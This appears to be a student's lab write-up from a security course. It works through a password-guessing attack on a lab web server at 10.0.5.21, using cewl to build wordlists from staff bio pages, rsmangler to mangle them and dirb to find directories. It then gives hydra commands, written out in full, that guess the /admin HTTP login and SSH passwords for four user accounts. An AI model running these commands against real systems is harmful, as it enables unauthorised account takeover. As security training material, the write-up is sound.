# Overview 
"Last week, during an exploit demonstration, we performed a hydra attack against the samwise account on cupcake.  This week, we will extend this sort of informed guessing attack against another target.  Trying to acquire easy to guess usernames/passwords is often the first step in the exploitation stage.  This is different from brute-force attempts which can be very processor-intensive, take a very long time and may not yield results."

# Scenario
"10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly a login or two."
***
# Password Guessing
## Part 1: NSLookup
<img width="443" height="66" alt="image" src="https://github.com/user-attachments/assets/8e1c1a24-3e2b-4475-b7a0-6ae27b0f078e" />

# Part 2: Gathering Info
<img width="443" height="66" alt="image" src="https://github.com/user-attachments/assets/a4e94b29-2b03-42da-a3d0-945c4fead704" /><br>
<img width="1264" height="793" alt="image" src="https://github.com/user-attachments/assets/fd74b801-1839-4d08-9049-86530e374174" /><br>

# Hacking the Shire Staff
## Wordlists and Dictionaries
"Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords. Many files are available to download but crawling websites is a useful way to gather words/usernames that may be uniquely associated with a particular organization."

## cewl
The Custom Wordlist Generator(cewl) included in Kali, crawls websites and creates a custom wordlist.  Spend some time reading the man page.  You will need to play with the depth flag to single out a member's biography.  Cewl has some issues and we will work through them as they appear.

1. Reading the Documentation
    * [Documentation](https://www.kali.org/tools/cewl/)<br>
<img width="836" height="280" alt="image" src="https://github.com/user-attachments/assets/f8156980-f235-49c6-b8e0-e45b8c8b6d78" /><br>
    * -w to write to a file
    * -d is depth (default is 2)
2. `cewl http://10.0.5.21/bios/frodo -d 2 -w frodo.txt`<br>
<img width="753" height="405" alt="image" src="https://github.com/user-attachments/assets/7ba112ea-6c67-40a6-b7aa-5f65493d02d0" /><br>
3. `cewl http://10.0.5.21/bios/pippin -d 2 -w pippin.txt`<br>
<img width="737" height="391" alt="image" src="https://github.com/user-attachments/assets/c0e58264-473c-4c71-ac42-67cd3569f22b" /><br>
4. `cewl http://10.0.5.21/bios/bilbo -d 2 -w bilbo.txt`<br>
<img width="802" height="382" alt="image" src="https://github.com/user-attachments/assets/bef6229b-9d1f-4e51-860c-d5c484c18699" /><br>
4. Grepping to Only get Proper nouns (only words with capital letters as the first letter) for each wordlists
  * [Answer](https://www.johndcook.com/blog/2023/07/17/searching-for-proper-nouns/) 
  * Can't grep and have the same input and output file so I used a temp file
5. Using Nano I deleted words like The, And and other words I thought didn't apply.

## rsmangler
"rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags."
* Note that switches disable certain "mangles"
* Select the 4-5 most unique words for each of the target users (so, create 4 lists total)
* Run rsmangler on each list - in the interest of time
    * password sizes will range from 9-12 characters (use min/max)
    * Ideally, you should have a list under 1,500 entries
    * The linux "wc" command (aka word count) can show you how many lines are in a file
    * Record the command you used

### rsmangler
* [Man page](https://www.kali.org/tools/rsmangler/)
    * Basic Usage: `rsmangler --file wordlist.txt --output mangled.txt`
    * --max, -x: maximum word length
    * --min, -m: minimum word length
    * All options are ON by default, these parameters turn them OFF
        * Since we are working with proper nouns I'm going to take the "ed" and "ing" endings off `-e` and `-i`
        * I don't see the point of allowing duplicates
        * Since I customized my wordlist I don't think an acronym has any shot of being the password used
        * 
`rsmangler --file bilbo.txt --output biblo-mangled.txt -m 9 -x 12  -e -i --allow-duplicates --a -s`

## Dirb
`dirb http://10.0.5.21`
<img width="732" height="449" alt="image" src="https://github.com/user-attachments/assets/4947da22-25c4-46c6-8208-ed892beb3902" />

**Found:** 
    * `/admin` -> Brings you to a sign-in popup
    * `/bios/` -> Brings you to the bios page
    * `/categories/` -> Brings you to a blank Categories page
    * `/tags/` -> Brings you to a blank tags page
    * `/bios/page/` -> Index page for /bios/page
    * /categories/index.html -> Nothing Burger
    * /tags/index.html -> Nothing Burger

**If you disable recursion you find different ones**
`dirb http://10.0.5.21 -r`

**Found:**
     * `/admin/` -> The admin page we found above
     * `/cgi-bin/` -> Forbidden to access
     * `/index.html` -> Recent Bios Page
     * `/sitemap.xml` -> Sitemap

## Cracking the http password
I'm going to use Hydra.
1. Cracking Bilbo<br>
`hydra -l bilbo -P bilbo-mangled.txt -t 3 http-post://10.0.5.21/admin`
    > <details><summary>Password</summary><img width="898" height="196" alt="image" src="https://github.com/user-attachments/assets/b7b8bd69-09d6-4265-895c-c0710c33e893" /></details>

2. Cracking Pippin<br>
`hydra -l pippin -P pippin-mangled.txt -t 3 http-post://10.0.5.21/admin`
    > <details><summary>Password</summary><img width="898" height="196" alt="image" src="https://github.com/user-attachments/assets/2f4d40fc-88a1-4fe7-9c10-f1b5a503a4f6" /></details>

3. Cracking Frodo<br>
`hydra -l Frodo -P frodo-mangled.txt -t 3 http-post://10.0.5.21/admin`
    > <details><summary>Password</summary><img width="898" height="196" alt="image" src="https://github.com/user-attachments/assets/1d703f7b-c364-44d1-b866-338f8eb717fd" /></details>

4. Cracking Samwise<br>
`hydra -l Samwise -P samwise-mangled.txt -t 3 http-post://10.0.5.21/admin`
    > <details><summary>Password</summary><img width="898" height="196" alt="image" src="https://github.com/user-attachments/assets/a97cd417-9ca0-48b5-b5bc-16754e24e649" /></details>

## Cracking SSH password
I'm going to use Hydra.
1. Cracking Bilbo<br>
`hydra -l bilbo.baggins -P bilbo-mangled.txt -t 3 10.0.5.21 ssh`
    > <details><summary>Password</summary><img width="907" height="279" alt="image" src="https://github.com/user-attachments/assets/150ad7c6-1d28-42ca-8bb4-92b1acf7f827" /></details>

2. Cracking Pippin<br>
`hydra -l peregrin.took -P pippin-mangled.txt -t 3 10.0.5.21 ssh`
    > <details><summary>Password</summary><img width="855" height="451" alt="image" src="https://github.com/user-attachments/assets/4c4c57c6-4aa2-413b-b7b0-410cf6b7acc6" /></details>

3. Cracking Frodo<br>
`hydra -l frodo.baggins -P frodo-mangled.txt -t 3 10.0.5.21 ssh`
    > <details><summary>Password</summary><img width="857" height="514" alt="image" src="https://github.com/user-attachments/assets/77ca9d99-a521-4b04-a01a-d79d48266ed0" /></details>

4. Cracking Samwise<br>
`hydra -l samwise.gamgee -P samwise-mangled.txt -t 3 10.0.5.21 ssh`
    > <details><summary>Password</summary><img width="815" height="288" alt="image" src="https://github.com/user-attachments/assets/b29e059b-77f5-42af-954f-446ed41c315f" /></details>